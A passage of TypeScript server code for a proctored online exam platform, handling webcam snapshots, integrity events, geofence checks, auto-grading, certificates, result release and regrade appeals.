      onBreak || starting ? "info" : severity === "warning" || severity === "high" ? severity : "info";
    const event: ProctorEvent = {
      id: nanoid(10),
      attemptId: attempt.id,
      type,
      severity: safeSeverity,
      message: (onBreak ? "[during a rest break / just after] " : starting && !String(message ?? "").startsWith(START_GRACE_NOTE) ? START_GRACE_NOTE : "") + String(message ?? "").slice(0, 500),
      at: now(),
      ...(type === "fullscreen_exit" ? { recordedDuringAttempt: true } : {}),
    };
    await proctorStore.add(event);
    if (event.severity === "info") return res.json({ ok: true, counted: false });

    const events = await proctorStore.forAttempt(attempt.id);
    const flags = flaggedCount(events);
    const summary = { ok: true, counted: true, flagCount: flags, integrity: scoreOf(events) };
    const exam = db.data!.exams.find((e) => e.id === attempt.examId);
    const limit = exam?.lockdown?.violationLimit ?? 0;
    if (exam?.proctored && flags >= Math.max(1, limit)) {
      const reason = limit <= 0
        ? "Auto-submitted: zero-tolerance integrity policy — a violation was detected."
        : `Auto-submitted: reached the integrity-violation limit (${flags}/${limit}).`;
      await finalizeAttemptInQueue(attempt, { reason });
      return res.json({ ...summary, autoSubmitted: true, terminationReason: reason });
    }
    res.json(summary);
  }).catch(next);
});

/** Per-attempt snapshot upload counter (see the trim note in the handler below). */
const snapshotUploads = new Map<string, number>();
app.post("/api/attempts/:id/snapshot", requireAuth, async (req, res) => {
  const user = currentUser(req)!;
  const attempt = db.data!.attempts.find((a) => a.id === req.params.id && a.candidateId === user.id);
  if (!attempt) return res.status(404).json({ error: "Attempt not found." });
  const image = req.body?.image;
  if (typeof image !== "string" || !image.startsWith("data:image/") || image.length > 300_000) {
    return res.status(400).json({ error: "Invalid snapshot." });
  }
  // Keep a rolling timeline of frames per attempt (capped so storage stays bounded).
  const SNAPSHOT_CAP = 24;
  const frame = { id: nanoid(12), attemptId: attempt.id, dataUrl: encryptString(image), at: now() };
  await snapshotStore.add(frame);
  // Trimming is its own delete-with-subselect query, so do it every 5th upload rather
  // than every one — storage stays bounded (cap + at most 4 extra frames) at a fifth of
  // the database work per student.
  const uploads = (snapshotUploads.get(attempt.id) ?? 0) + 1;
  snapshotUploads.set(attempt.id, uploads);
  if (uploads % 5 === 0) await snapshotStore.trim(attempt.id, SNAPSHOT_CAP);
  res.json({ ok: true });
});

/**
 * Batched proctoring data upload endpoint.
 *
 * Combines multiple data types (snapshots, events, answers, geofence) in a single
 * request to reduce HTTP overhead on slow connections. Returns piggybacked control
 * channel data so clients don't need a separate poll.
 *
 * Payload format (all fields optional):
 *   t: number          - Client timestamp
 *   s: Snapshot[]      - Webcam snapshots [{image, capturedAt}]
 *   e: Event[]         - Proctor events [{type, severity, message, at}]
 *   a: Answer[]        - Answers [{questionId, value, at}]
 *   g: Geofence        - Geofence ping {lat, lng, accuracy, deviceId, clientError?}
 */
app.post("/api/attempts/:id/batch", requireAuth, (req, res, next) => {
  void handleAttemptBatch(req, res).catch(next);
});

async function handleAttemptBatch(req: Request, res: Response) {
  const user = currentUser(req)!;
  const attempt = db.data!.attempts.find((a) => a.id === req.params.id && a.candidateId === user.id);
  if (!attempt) return res.status(404).json({ error: "Attempt not found." });

  const exam = db.data!.exams.find((e) => e.id === attempt.examId);
  const isSubmitted = attempt.status === "submitted";
  const ld = exam?.lockdown;

  // Result tracking
  const answerResults: { questionId: string; ok: boolean; error?: string; lateSync?: boolean }[] = [];
  let autoSubmitted = false;

  // Process snapshots
  const snapshots = req.body?.s;
  if (Array.isArray(snapshots) && !isSubmitted) {
    const SNAPSHOT_CAP = 24;
    for (const snap of snapshots) {
      const image = snap?.image;
      if (typeof image !== "string" || !image.startsWith("data:image/") || image.length > 300_000) {
        continue; // Skip invalid snapshots
      }
      const frame = { id: nanoid(12), attemptId: attempt.id, dataUrl: encryptString(image), at: now() };
      await snapshotStore.add(frame);
      const uploads = (snapshotUploads.get(attempt.id) ?? 0) + 1;
      snapshotUploads.set(attempt.id, uploads);
      if (uploads % 5 === 0) await snapshotStore.trim(attempt.id, SNAPSHOT_CAP);
    }
  }

  // Process proctor events
  const events = req.body?.e;
  if (Array.isArray(events) && !isSubmitted) {
    const onBreak = inEventGrace(attempt);
    for (const evt of events) {
      const { type, severity, message } = evt ?? {};
      if (!(PROCTOR_EVENT_TYPES as readonly string[]).includes(type)) continue;
      const starting = !onBreak && inExamStartGrace(attempt, type);
      const safeSeverity: ProctorEvent["severity"] =
        onBreak || starting ? "info" : severity === "warning" || severity === "high" ? severity : "info";
      const event: ProctorEvent = {
        id: nanoid(10),
        attemptId: attempt.id,
        type,
        severity: safeSeverity,
        message: (onBreak ? "[during a rest break / just after] " : starting && !String(message ?? "").startsWith(START_GRACE_NOTE) ? START_GRACE_NOTE : "") + String(message ?? "").slice(0, 500),
        at: now(),
      };
      await proctorStore.add(event);

      // Check violation limit for auto-submit
      if (exam?.proctored && event.severity !== "info" && !autoSubmitted) {
        const limit = ld?.violationLimit ?? 0;
        const flags = flaggedCount(cleanEvents(await proctorStore.forAttempt(attempt.id), attempt.submittedAt));
        const threshold = limit <= 0 ? 1 : limit;
        if (flags >= threshold) {
          const reason = limit <= 0
            ? "Auto-submitted: zero-tolerance integrity policy — a violation was detected."
            : `Auto-submitted: reached the integrity-violation limit (${flags}/${limit}).`;
          await forceSubmitAttempt(attempt, reason);
          autoSubmitted = true;
        }
      }
    }
  }

  // Process answers
  const answers = req.body?.a;
  if (Array.isArray(answers)) {
    await withAttemptWrite(attempt.id, async () => {
      const deadline = attemptDeadlineMs(attempt);
      for (const ans of answers) {
        const { questionId, value, at: clientSavedAt } = ans ?? {};
        if (!questionId) continue;

        const lateSync = attempt.status !== "in_progress" && lateSyncEligible(attempt, deadline, clientSavedAt);
        if (attempt.status !== "in_progress" && !lateSync) {
          answerResults.push({ questionId, ok: false, error: "Attempt already submitted." });
          continue;
        }

        // Hard close check
        if (Date.now() > deadline && !lateSync) {
          answerResults.push({ questionId, ok: false, error: "Time is up." });
          continue;
        }

        const question = servedQuestions(attempt).find((q) => q.id === questionId);
        if (!question) {
          answerResults.push({ questionId, ok: false, error: "Invalid question." });
          continue;
        }

        // File upload validation
        if (question.type === "file_upload" && value) {
          const v = await validateUploadAnswer(String(value));
          if (!v.ok) {
            answerResults.push({ questionId, ok: false, error: v.reason });
            continue;
          }
        }

        const answer = await answerStore.prepareResponse(attempt.id, questionId, value);
        if (isStaleAnswer(answer.clientSavedAt, clientSavedAt)) {
          answerResults.push({ questionId, ok: true }); // an older copy that arrived late: the newer one stays
          continue;
        }
        const answerStamp = trustedStamp(clientSavedAt);
        if (answerStamp !== undefined) answer.clientSavedAt = answerStamp;

        if (lateSync) {
          const r = gradeOne(paramComputed(question, attempt), answer.value, {
            negativeMarking: exam?.negativeMarking ?? 0,
            partialCredit: exam?.partialCredit ?? false,
          });
          answer.awardedPoints = r.awarded;
          answer.correct = r.correct;
          answer.needsReview = r.needsReview;
          answer.gradedBy = r.needsReview ? null : "auto";
          await answerStore.upsert(answer);
          if (r.needsReview) attempt.gradingStatus = "pending_review";
          const allAnswers = await answerStore.forAttempt(attempt.id);
          const { passed } = recomputeAttempt(attempt, allAnswers);
          if (attempt.gradingStatus === "auto_graded" && passed) {
            const cert = issueCertificate(attempt);
            if (cert) await db.upsert("certificates", cert);
          }
          await db.upsert("attempts", attempt);
          answerResults.push({ questionId, ok: true, lateSync: true });
        } else {
          await answerStore.upsert(answer);
          answerResults.push({ questionId, ok: true });
        }
      }
    });
  }

  // Process geofence ping (mirrors /api/attempts/:id/geofence-ping logic)
  const geo = req.body?.g;
  if (geo && !isSubmitted && ld?.requireGeofence && ld.geofenceContinuousMonitoring) {
    const { browser, os } = classifyUserAgent(req.get("user-agent"));
    const deviceId = typeof geo.deviceId === "string" ? geo.deviceId.slice(0, 100) : null;
    const base = {
      id: nanoid(), registrationId: attempt.registrationId, attemptId: attempt.id, examId: exam!.id, candidateId: user.id,
      ipAddress: req.ip ?? null, deviceId, browser, operatingSystem: os, at: now(),
    } as const;
    const grace = ld.geofenceGraceSeconds ?? 120;

    let allowed: boolean;
    let distanceMeters: number | null = null;
    let nearestCenterLabel: string | null = null;
    let eventType: GeofenceLog["eventType"];
    let lat: number | null = null, lng: number | null = null, accuracy: number | null = null;

    const clientError = geo.clientError;
    if (clientError === "GPS_DISABLED" || clientError === "GPS_PERMISSION_DENIED") {
      allowed = false;
      eventType = clientError;
    } else {
      lat = Number(geo.lat);
      lng = Number(geo.lng);
      accuracy = geo.accuracy == null ? null : Number(geo.accuracy);
      if (!Number.isFinite(lat) || !Number.isFinite(lng) || lat < -90 || lat > 90 || lng < -180 || lng > 180) {
        // Invalid coords - skip geofence processing for this batch
        allowed = true; // Don't penalize for bad data in batch
        eventType = "DENIED";
      } else {
        const centers = ld.geofenceCenters ?? [];
        const minAccuracy = ld.geofenceMinAccuracyM ?? 20;
        const result = nearestGeofence(lat, lng, centers);
        distanceMeters = result.distanceMeters;
        nearestCenterLabel = result.center?.label ?? null;
        if (centers.length === 0) { allowed = false; eventType = "DENIED"; }
        else if (accuracy != null && accuracy > minAccuracy) { allowed = false; eventType = "LOW_ACCURACY"; }
        else { allowed = result.inside; eventType = result.inside ? "ENTRY" : "EXIT"; }
      }
    }

    const log: GeofenceLog = { ...base, lat, lng, accuracy, distanceMeters, nearestCenterLabel, insideGeofence: allowed, eventType };
    await geofenceStore.add(log);

    // Update attempt geofence state
    if (allowed) {
      if (attempt.geofenceOutsideSince) {
        attempt.geofenceOutsideSince = null;
        attempt.geofenceLocked = false;
        if (attempt.geofencePauseAuto && attempt.paused) {
          attempt.pausedMs = (attempt.pausedMs ?? 0) + Math.max(0, Date.now() - new Date(attempt.pausedAt ?? now()).getTime());
          attempt.paused = false;
          attempt.pausedAt = null;
          attempt.geofencePauseAuto = false;
        }
        await db.upsert("attempts", attempt);
      }
    } else {
      if (!attempt.geofenceOutsideSince) {
        attempt.geofenceOutsideSince = now();
        await proctorStore.add({ id: nanoid(10), attemptId: attempt.id, type: "geofence_exit", severity: "warning", message: "Left every approved examination area.", at: now() });
      }
      await db.upsert("attempts", attempt);
      await applyGeofencePolicy(attempt, exam!);
    }
  }

  // Build piggybacked control response
  const control = {
    paused: !!attempt.paused,
    pauseReason: attempt.pauseReason ?? null,
    terminated: !!attempt.terminated || attempt.status === "submitted",
    terminationReason: attempt.terminationReason ?? null,
    messages: attempt.proctorMessages ?? [],
    deadlineAt: new Date(attemptDeadlineMs(attempt)).toISOString(),
    serverNow: now(),
    geofenceLocked: !!attempt.geofenceLocked,
    geofenceOutsideSince: attempt.geofenceOutsideSince ?? null,
    geofencePauseAuto: !!attempt.geofencePauseAuto,
  };

  res.json({
    ok: true,
    control,
    answerResults: answerResults.length > 0 ? answerResults : undefined,
    autoSubmitted: autoSubmitted || undefined,
  });
}

/** Recompute an attempt's score/passed from the points currently awarded on its answers. */
function recomputeAttempt(attempt: Attempt, answers: Answer[]) {
  const exam = db.data!.exams.find((e) => e.id === attempt.examId)!;
  const questions = servedQuestions(attempt);
  const totalPoints = questions.reduce((s, q) => s + q.points, 0) || 1;
  let earned = 0;
  for (const q of questions) {
    const ans = answers.find((a) => a.questionId === q.id);
    // Allow negative awards (negative marking); bound each to ±points.
    earned += Math.max(-q.points, Math.min(q.points, ans?.awardedPoints ?? 0));
  }
  // Negative marking can push the raw total below zero — the reported score floors at 0.
  const raw = Math.max(0, Math.round((earned / totalPoints) * 100));
  // Apply the exam's grade curve (if any). Pass/fail and the final score use the curved value;
  // the raw value is preserved for transparency.
  const score = applyCurve(raw, exam.gradeScale);
  attempt.rawScore = raw;
  attempt.score = score;
  attempt.passed = score >= exam.passingScore;
  return { score, passed: attempt.passed, exam };
}

/** For a parameterized question, return a copy whose `correctAnswer` is computed
 *  from this attempt's frozen variable values (rounded to remove FP noise);
 *  any other question is returned unchanged. Used for grading and review display. */
function paramComputed(q: Question, attempt: Attempt): Question {
  if (q.type !== "parameterized" || !q.paramFormula) return q;
  const vals = attempt.paramValues?.[q.id];
  if (!vals) return q;
  const computed = tryEvalExpr(q.paramFormula, vals);
  if (computed == null) return { ...q, correctAnswer: "" };
  return { ...q, correctAnswer: String(Math.round(computed * 1e6) / 1e6) };
}

/** The question as a given attempt saw it: parameterized prompts get this attempt's
 *  values substituted and its correct answer computed; all other questions pass through. */
function attemptQuestion(q: Question, attempt: Attempt): Question {
  if (q.type !== "parameterized") return q;
  const vals = attempt.paramValues?.[q.id];
  const withAnswer = paramComputed(q, attempt);
  return { ...withAnswer, prompt: vals ? substituteParams(q.prompt, vals) : q.prompt };
}

/**
 * Auto-grade an attempt on submission. Objective questions (mcq/true_false) and
 * short answers that match an accepted answer are graded immediately. Short
 * answers that don't match are awarded 0 provisionally and flagged for a human
 * grade — the attempt then sits in "pending_review" until a grader releases it.
 */
function gradeAttempt(attempt: Attempt, answers: Answer[]) {
  const questions = servedQuestions(attempt);
  const gExam = db.data!.exams.find((e) => e.id === attempt.examId);
  const markOpts = { negativeMarking: gExam?.negativeMarking ?? 0, partialCredit: gExam?.partialCredit ?? false };
  let needsReview = false;
  for (const q of questions) {
    const ans = answers.find((a) => a.questionId === q.id);
    // If the question was edited after this attempt started, its answer is voided:
    // recorded blank, scores 0, and is not sent for manual review.
    if (q.updatedAt && q.updatedAt > attempt.startedAt) {
      if (ans) {
        ans.value = "";
        ans.awardedPoints = 0;
        ans.correct = false;
        ans.needsReview = false;
        ans.gradedBy = "auto";
      }
      continue;
    }
    const r = gradeOne(paramComputed(q, attempt), ans?.value, markOpts);
    if (r.needsReview) needsReview = true;
    if (ans) {
      ans.awardedPoints = r.awarded;
      ans.correct = r.correct;
      ans.needsReview = r.needsReview;
      ans.gradedBy = r.needsReview ? null : "auto";
    }
  }

  attempt.status = "submitted";
  attempt.submittedAt = now();
  attempt.gradingStatus = needsReview ? "pending_review" : "auto_graded";
  attempt.releasedAt = needsReview ? null : now();
  const { score, passed } = recomputeAttempt(attempt, answers);
  return { score, passed, needsReview };
}

/** Issue a certificate for a passed attempt if one doesn't already exist. */
function buildCertificate(attempt: Attempt): Certificate | null {
  if (!attempt.passed) return null;
  const exam = db.data!.exams.find((e) => e.id === attempt.examId);
  if (exam?.practice) return null; // practice attempts never earn certificates
  const existing = db.data!.certificates.find((c) => c.attemptId === attempt.id);
  if (existing) return existing;
  const cert: Certificate = {
    id: nanoid(12),
    certNumber: "CERT-" + nanoid(8).toUpperCase(),
    attemptId: attempt.id,
    candidateId: attempt.candidateId,
    examId: attempt.examId,
    score: attempt.score!,
    issuedAt: now(),
  };
  return cert;
}

function publishCertificate(cert: Certificate) {
  if (db.data!.certificates.some((c) => c.id === cert.id)) return;
  db.data!.certificates.push(cert);
  dispatchWebhook(cert.tenantId ?? null, "certificate.issued", { certNumber: cert.certNumber, candidateId: cert.candidateId, examId: cert.examId, score: cert.score });
}

function issueCertificate(attempt: Attempt): Certificate | null {
  const cert = buildCertificate(attempt);
  if (cert) publishCertificate(cert);
  return cert;
}

/** True while an attempt is paused (e.g. a rest break) and for a short grace period after it resumes.
 *  Integrity events in that window are recorded for the record but never counted against the student. */
function inEventGrace(a: Attempt): boolean {
  return !!a.paused || (!!a.eventGraceUntil && Date.now() < new Date(a.eventGraceUntil).getTime());
}

/** The exam has only just opened and this is one of the flags a computer can raise by itself while settling (focus taken by a
 *  pop-up or the camera prompt, the switch into fullscreen, a second display not yet noticed). It is recorded as information only
 *  (see shared/startGrace.ts). Also protects browsers still running an older copy of the exam page. */
function inExamStartGrace(a: Attempt, type: unknown): boolean {
  return isStartGraceType(type) && inStartGrace(Date.now() - new Date(a.startedAt).getTime());
}

/**
 * Grade and commit the submission before updating the mirror or sending notifications.
 * Manual, forced, and overdue submissions go through the same per-attempt queue.
 */
async function finalizeAttempt(a: Attempt, options: { reason?: string; overdue?: boolean } = {}) {
  return withAttemptWrite(a.id, () => finalizeAttemptInQueue(a, options));
}

async function finalizeAttemptInQueue(a: Attempt, options: { reason?: string; overdue?: boolean }) {
  if (a.status === "submitted" || (options.overdue && (a.status !== "in_progress" || Date.now() <= attemptDeadlineMs(a)))) return null;

  const staged = { ...a };
  if (options.reason) {
    staged.paused = false;
    staged.pausedAt = null;
    staged.terminated = true;
    staged.terminationReason = options.reason;
  }
  const answers = await answerStore.forAttempt(a.id);
  const { score, passed, needsReview } = gradeAttempt(staged, answers);
  const reg = db.data!.registrations.find((r) => r.id === a.registrationId);
  const certificate = !needsReview && passed ? buildCertificate(staged) : null;
  await db.transaction(async (tx) => {
    await tx.upsertAnswers(staged.tenantId ?? null, answers);
    await tx.upsert("attempts", staged);
    if (reg) await tx.upsert("registrations", { ...reg, status: "submitted" });
    if (certificate) await tx.upsert("certificates", certificate);
  });

  Object.assign(a, staged);
  if (reg) reg.status = "submitted";
  dispatchWebhook(a.tenantId ?? null, "attempt.submitted", { attemptId: a.id, examId: a.examId, candidateId: a.candidateId, score, passed, gradingStatus: a.gradingStatus });
  if (certificate) publishCertificate(certificate);
  if (!options.overdue && !needsReview) void notifyResultReleased(a);
  return { attempt: a, certificate, pendingReview: needsReview };
}

async function forceSubmitAttempt(a: Attempt, reason: string): Promise<boolean> {
  return (await finalizeAttempt(a, { reason })) !== null;
}

/**
 * Apply the exam's geofence exit policy once a continuous-monitoring grace period has
 * fully elapsed while a candidate remains outside every approved area. Shared by the
 * geofence-ping handler (immediate, on the candidate's own request) and the periodic
 * sweep (a client that simply stops pinging instead of returning can't dodge the
 * policy that way — the sweep applies it independently). No-ops once already applied
 * for the current outside-period, or once the attempt has returned/submitted.
 */
async function applyGeofencePolicy(a: Attempt, exam: Exam): Promise<void> {
  if (a.status === "submitted" || !a.geofenceOutsideSince) return;
  const ld = exam.lockdown;
  const grace = ld.geofenceGraceSeconds ?? 120;
  if (!graceExpired(a.geofenceOutsideSince, grace)) return;
  const policy = ld.geofenceExitPolicy ?? "warn";
  if (policy === "pause" && a.paused && a.geofencePauseAuto) return; // already paused for this outside-period
  if (policy === "lock" && a.geofenceLocked) return; // already locked for this outside-period
  if (policy === "warn") return; // logged at exit; nothing further to auto-apply

  await proctorStore.add({
    id: nanoid(10), attemptId: a.id, type: "geofence_exit", severity: "high",
    message: `Grace period expired while outside every approved area (policy: ${policy}).`, at: now(),
  });

  if (policy === "pause") {
    a.paused = true; a.pausedAt = now(); a.geofencePauseAuto = true;
    await db.upsert("attempts", a);
  } else if (policy === "lock") {
    a.geofenceLocked = true;
    await db.upsert("attempts", a);
  } else {
    const reason = policy === "terminate"
      ? "Terminated: left the approved examination area and did not return within the grace period."
      : "Auto-submitted: left the approved examination area and did not return within the grace period.";
    await forceSubmitAttempt(a, reason);
  }
}

// Screen Wake Lock reporting — unlike geofence's ongoing "currently outside" state,
// a device-asleep condition is only detectable in hindsight (the tab wasn't running
// to report anything while suspended), so there's no separate "still asleep" phase
// to track: the client reports the gap once it's already back. A "pause" resume
// action behaves like a manual proctor pause (requires proctor action to resume,
// via the existing Live Monitor capability) rather than auto-resuming like
// geofence's auto-pause does — the logged event's message is the audit trail for why.
app.post("/api/attempts/:id/wake-lock-event", requireAuth, async (req, res) => {
  const user = currentUser(req)!;
  const attempt = db.data!.attempts.find((a) => a.id === req.params.id && a.candidateId === user.id);
  if (!attempt || attempt.status !== "in_progress") return res.status(404).json({ error: "Attempt not found." });
  const exam = db.data!.exams.find((e) => e.id === attempt.examId);
  const ld = exam?.lockdown;
  const { type, inactiveSeconds } = req.body ?? {};

  if (type === "unsupported") {
    await proctorStore.add({
      id: nanoid(10), attemptId: attempt.id, type: "wake_lock_unsupported",
      severity: ld?.wakeLockFailureAction === "notify_invigilator" ? "warning" : "info",
      message: "Browser does not support the Screen Wake Lock API.", at: now(),
    });
    return res.json({ ok: true });
  }

  if (type === "inactive_resumed") {
    const secs = Math.max(0, Number(inactiveSeconds) || 0);
    await proctorStore.add({
      id: nanoid(10), attemptId: attempt.id, type: "device_resumed",
      severity: secs >= 30 && !inEventGrace(attempt) ? "warning" : "info",
      message: `Device appeared inactive for ${Math.round(secs)}s before resuming.`, at: now(),
    });
    if (secs >= 30 && !inEventGrace(attempt)) {
      const action = ld?.wakeLockResumeAction ?? "continue";
      if (action === "pause") {
        attempt.paused = true; attempt.pausedAt = now();
        await db.upsert("attempts", attempt);
      } else if (action === "auto_submit") {
        await forceSubmitAttempt(attempt, "Auto-submitted: device was inactive/asleep beyond the allowed threshold.");
      }
    }
    return res.json({ attempt: { paused: !!attempt.paused } });
  }

  res.status(400).json({ error: "Unknown wake-lock event type." });
});

app.post("/api/attempts/:id/submit", requireAuth, async (req, res, next) => {
  const user = currentUser(req)!;
  const attempt = db.data!.attempts.find((a) => a.id === req.params.id && a.candidateId === user.id);
  if (!attempt) return res.status(404).json({ error: "Attempt not found." });
  if (attempt.status === "submitted") {
    return res.json({ attempt });
  }
  const examForSubmit = db.data!.exams.find((e) => e.id === attempt.examId);
  const sebSub = verifyLockedBrowser(req, examForSubmit);
  if (!sebSub.ok) return res.status(403).json({ error: sebSub.reason, sebRequired: true });
  try {
    res.json(await finalizeAttempt(attempt) ?? { attempt });
  } catch (error) {
    next(error);
  }
});

// ---------------------------------------------------------------- RESULTS
app.get("/api/attempts/:id/result", requireAuth, async (req, res) => {
  const user = currentUser(req)!;
  const attempt = db.data!.attempts.find((a) => a.id === req.params.id && a.candidateId === user.id);
  if (!attempt) return res.status(404).json({ error: "Attempt not found." });
  if (attempt.status !== "submitted") return res.status(409).json({ error: "Results are available after submission." });
  const exam = db.data!.exams.find((e) => e.id === attempt.examId)!;
  const pendingReview = attempt.gradingStatus === "pending_review";
  // Scheduled release: hold the score from the student until the release time
  // (an explicit resultsReleaseAt, or else the exam's Scheduler close time).
  const releaseAt = resultsHeldUntil(exam);
  const held = !!releaseAt && new Date(releaseAt).getTime() > Date.now();
  const hide = pendingReview || held; // don't reveal marks/answers yet
  const questions = servedQuestions(attempt);
  const answers = await answerStore.forAttempt(attempt.id);
  const review = questions.map((rawQ) => {
    const q = attemptQuestion(rawQ, attempt);
    const ans = answers.find((a) => a.questionId === q.id);
    return {
      questionId: q.id,
      prompt: q.prompt,
      type: q.type,
      yourAnswer: displayAnswer(q, ans?.value),
      // While a result is pending review or held for scheduled release, don't reveal correct answers or marks yet.
      correctAnswer: hide ? "" : displayCorrect(q),
      correct: hide ? null : (ans?.correct ?? false),
      awardedPoints: hide ? null : (ans?.awardedPoints ?? 0),
      needsReview: ans?.needsReview ?? false,
      feedback: hide ? null : (ans?.feedback ?? null),
      rubric: q.rubric ?? null,
      rubricScores: hide ? null : (ans?.rubricScores ?? null),
      explanation: hide ? null : (q.explanation ?? null),
      points: q.points,
    };
  });
  const certificate = db.data!.certificates.find((c) => c.attemptId === attempt.id) ?? null;
  const events = cleanEvents(await proctorStore.forAttempt(attempt.id), attempt.submittedAt);
  // When held, blank the score so the client can't read it from the attempt object.
  const safeAttempt = held ? { ...attempt, score: null, rawScore: null, passed: null } : attempt;
  const myRegrade = db.data!.regradeRequests.find((r) => r.attemptId === attempt.id) ?? null;
  res.json({
    attempt: safeAttempt, exam, review, certificate, proctorEvents: events,
    tenantName: db.data!.tenants.find((x) => x.id === user.tenantId)?.name ?? null,
    gradingStatus: attempt.gradingStatus ?? "auto_graded",
    held, releaseAt: held ? releaseAt : null,
    letter: hide ? null : letterFor(attempt.score ?? 0, exam.gradeBands),
    // Whether this released result can be appealed, and the status of any existing appeal.
    canAppeal: !hide && attempt.status === "submitted",
    regrade: myRegrade ? { status: myRegrade.status, reason: myRegrade.reason, response: myRegrade.response ?? null, createdAt: myRegrade.createdAt } : null,
  });
});

// Candidate: request a review (appeal) of a released result.
app.post("/api/attempts/:id/regrade", requireAuth, async (req, res) => {
  const user = currentUser(req)!;
  const attempt = db.data!.attempts.find((a) => a.id === req.params.id && a.candidateId === user.id);
  if (!attempt) return res.status(404).json({ error: "Attempt not found." });
  const exam = db.data!.exams.find((e) => e.id === attempt.examId);
  const heldUntil = resultsHeldUntil(exam);
  const held = !!heldUntil && new Date(heldUntil).getTime() > Date.now();
  if (attempt.gradingStatus === "pending_review" || held) return res.status(409).json({ error: "Results aren't available yet." });
  const reason = String(req.body?.reason ?? "").trim();
  if (reason.length < 10) return res.status(400).json({ error: "Please give a reason (at least 10 characters)." });
  const existing = db.data!.regradeRequests.find((r) => r.attemptId === attempt.id && r.status === "open");
  if (existing) return res.status(409).json({ error: "You already have an open review request for this result." });
  const reqRow: RegradeRequest = {
    id: nanoid(10), tenantId: user.tenantId, attemptId: attempt.id, candidateId: user.id, examId: attempt.examId,
    reason: reason.slice(0, 2000), status: "open", scoreBefore: attempt.score ?? null, createdAt: now(),
  };
  db.data!.regradeRequests.push(reqRow);
  await db.upsert("regradeRequests", reqRow);
  res.json({ regrade: { status: reqRow.status, reason: reqRow.reason, response: null, createdAt: reqRow.createdAt } });
});

// ---------------------------------------------------------------- CERTIFICATES
app.get("/api/certificates", requireAuth, (req, res) => {
  const user = currentUser(req)!;
  const certs = db.data!.certificates
    .filter((c) => c.candidateId === user.id)
    .map((c) => ({ ...c, exam: db.data!.exams.find((e) => e.id === c.examId) }));
  res.json({ certificates: certs });
});

// Public — no auth (employers verify here).
app.get("/api/verify/:certNumber", (req, res) => {
  const cert = db.data!.certificates.find(
    (c) => c.certNumber.toLowerCase() === req.params.certNumber.toLowerCase(),
  );
  if (!cert) return res.json({ valid: false });
  const exam = db.data!.exams.find((e) => e.id === cert.examId);
  const holder = db.data!.users.find((u) => u.id === cert.candidateId);
  res.json({
    valid: true,
    certificate: {
      certNumber: cert.certNumber,
      score: cert.score,
      issuedAt: cert.issuedAt,
      examTitle: exam?.title ?? "Examination",
      holderName: holder?.name ?? "Candidate",
    },
  });
});

// ================================================================ ADMIN
type QDefaults = Pick<Question, "correctAnswer" | "correctAnswers" | "tolerance"> & Partial<Question>;
function questionDefaults(type: Question["type"]): QDefaults {
  // Reset every type-specific shape so switching a question's type can't leave
  // stale answer keys behind.
  const base: QDefaults = {
    correctAnswer: "", correctAnswers: [], tolerance: 0,
    options: undefined, matchPairs: undefined, sequence: undefined, blanks: undefined, hotspots: undefined, imageUrl: undefined,
    paramVariables: undefined, paramFormula: undefined, paramTolerance: undefined,
    mediaKind: undefined, mediaAssetIds: undefined, mediaExternalUrl: undefined, passageText: undefined, passageGroupId: undefined,
    mediaConfig: undefined, answerFormat: undefined,
  };
  if (type === "true_false") return { ...base, options: ["true", "false"] };
  if (type === "mcq" || type === "multi_select") return { ...base, options: ["Option 1", "Option 2"] };
  if (type === "matching") return { ...base, matchPairs: [{ left: "", right: "" }, { left: "", right: "" }] };
  if (type === "ordering") return { ...base, sequence: ["", ""] };
  if (type === "cloze") return { ...base, blanks: [[""]] };
  if (type === "hotspot") return { ...base, hotspots: [] };
  if (type === "parameterized") return { ...base, paramVariables: [], paramFormula: "", paramTolerance: 0 };
  if (type === "media_comprehension") {
    return { ...base, answerFormat: "mcq", options: ["Option 1", "Option 2"], mediaConfig: { preventDownload: true } };
  }
  // short / numeric / essay / code / file_upload — free-form, no options
  return base;
}

// Batch 5 of the permission migration (see test/permissions.test.ts): the
// list/overview reads match GRADERS via exams.view; every mutation below
// (create/duplicate/edit/assign/questions/publish/delete) was
// requireRole("admin") alone and maps to exams.edit/create/publish/delete.
// First route migrated for the tenant retrofit (Phase C proof-of-pattern —
// see the tenant-retrofit plan). questions/attempts joined by examId don't
// need their own tenantId check: those FKs only ever point at same-tenant
// exams once the top-level list below is filtered.
app.get("/api/admin/exams", requirePermission("exams.view"), (req, res) => {
  const items = tenantExams(currentTenantId(req)).map((exam) => ({
    exam,
    questionCount: db.data!.questions.filter((q) => q.examId === exam.id).length,
    attemptCount: db.data!.attempts.filter((a) => a.examId === exam.id).length,
  }));
  res.json({ items });
});

// Aggregated data for the Manage-Exams dashboard (cards, charts, exam cards).
app.get("/api/admin/exams-overview", requirePermission("exams.view"), (req, res) => {
  const tenantId = currentTenantId(req);
  let passMark = 50;
  try { if (tenantId) passMark = getOrgSettings(tenantId).defaultPassingScore ?? 50; } catch { /* no settings row yet */ }
  res.json(buildExamsOverview(db.data!, { tenantId, nowMs: Date.now(), passMark }));
});

app.post("/api/admin/exams", requirePermission("exams.create"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const settings = tenantId ? getOrgSettings(tenantId) : null;
  const exam: Exam = {
    id: nanoid(10),
    tenantId: tenantId ?? undefined,
    title: (req.body?.title ?? "").trim() || "Untitled examination",
    code: (req.body?.code ?? "").trim(),
    description: "",
    durationMinutes: 30,
    passingScore: settings?.defaultPassingScore ?? 60,
    proctored: settings?.defaultProctored ?? true,
    status: "draft",
    enrollment: "open",
    lockdown: { ...DEFAULT_LOCKDOWN },
    shuffleQuestions: true,
    shuffleOptions: true,
    questionsPerAttempt: null,
    negativeMarking: 0,
    partialCredit: false,
    sections: [],
    createdAt: now(),
  };
  db.data!.exams.push(exam);
  await db.upsert("exams", exam);
  await recordAudit(req, "exam.created", exam.title);
  res.json({ exam });
});

// Duplicate an exam as a template — clones the exam and all its questions (draft).
app.post("/api/admin/exams/:id/duplicate", requirePermission("exams.create"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const src = db.data!.exams.find((e) => e.id === req.params.id && e.tenantId === tenantId);
  if (!src) return res.status(404).json({ error: "Exam not found." });
  const clone: Exam = JSON.parse(JSON.stringify(src));
  clone.id = nanoid(10);
  clone.title = `${src.title || "Untitled examination"} (copy)`;
  clone.code = src.code ? `${src.code}-COPY` : "";
  clone.status = "draft";
  clone.createdAt = now();
  // Remap section ids so the copy is fully independent.
  const secMap = new Map<string, string>();
  clone.sections = (clone.sections ?? []).map((s) => { const nid = nanoid(6); secMap.set(s.id, nid); return { ...s, id: nid }; });
  const clonedQuestions: Question[] = [];
